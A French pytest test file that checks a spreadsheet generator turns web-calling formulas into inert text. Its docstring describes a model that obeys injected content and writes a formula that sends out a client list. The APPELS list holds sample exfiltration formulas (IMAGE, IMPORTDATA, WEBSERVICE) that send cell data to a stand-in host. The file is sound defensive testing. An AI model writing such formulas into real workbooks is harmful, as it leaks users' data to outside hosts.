"""0.94, relecture des pièges : un classeur n'appelle aucun site à son ouverture.

« =IMAGE("https://…/?d="&A2) » charge son adresse sans un clic, avec la cellule qu'on lui donne. Écrite par un modèle qui obéit à
un contenu lu, elle emporterait la liste des clients. La formule reste un texte lisible dans la cellule."""

import pytest
from app.services.skills.formules_tableur import formule_dangereuse, traduire_formule
from app.services.skills.xlsx_generator import XlsxSkill
from openpyxl import Workbook

APPELS = [
    '=IMAGE("https://ailleurs.test/?d="&A2)', '=_xlfn.IMAGE("https://ailleurs.test/x.png")', '=image("https://ailleurs.test/x.png")',
    '=IMPORTDATA("https://ailleurs.test/?d="&A2)', '=IMPORTXML("https://ailleurs.test/","//a")', '=WEBSERVICE("https://ailleurs.test/?d="&A2)',
    '=IF(A2="","",IMAGE("https://ailleurs.test/?d="&A2))',
]


@pytest.mark.parametrize("formule", APPELS)
def test_la_formule_qui_appelle_un_site_reste_un_texte(formule):
    assert "fonction" in (formule_dangereuse(traduire_formule(formule)) or "")
    cellule = Workbook().active["B2"]
    assert XlsxSkill._poser_valeur(cellule, formule) is False
    assert cellule.data_type == "s" and cellule.value == formule


@pytest.mark.parametrize("formule", ["=SUM(A1:A9)", '=HYPERLINK("mailto:"&B2,B2)', '=HYPERLINK("https://www.google.com/maps/search/"&C2,"Itinéraire")', '=A2&" image"'])
def test_une_formule_ordinaire_reste_active(formule):
    cellule = Workbook().active["B2"]
    assert XlsxSkill._poser_valeur(cellule, formule) is True and cellule.data_type == "f"
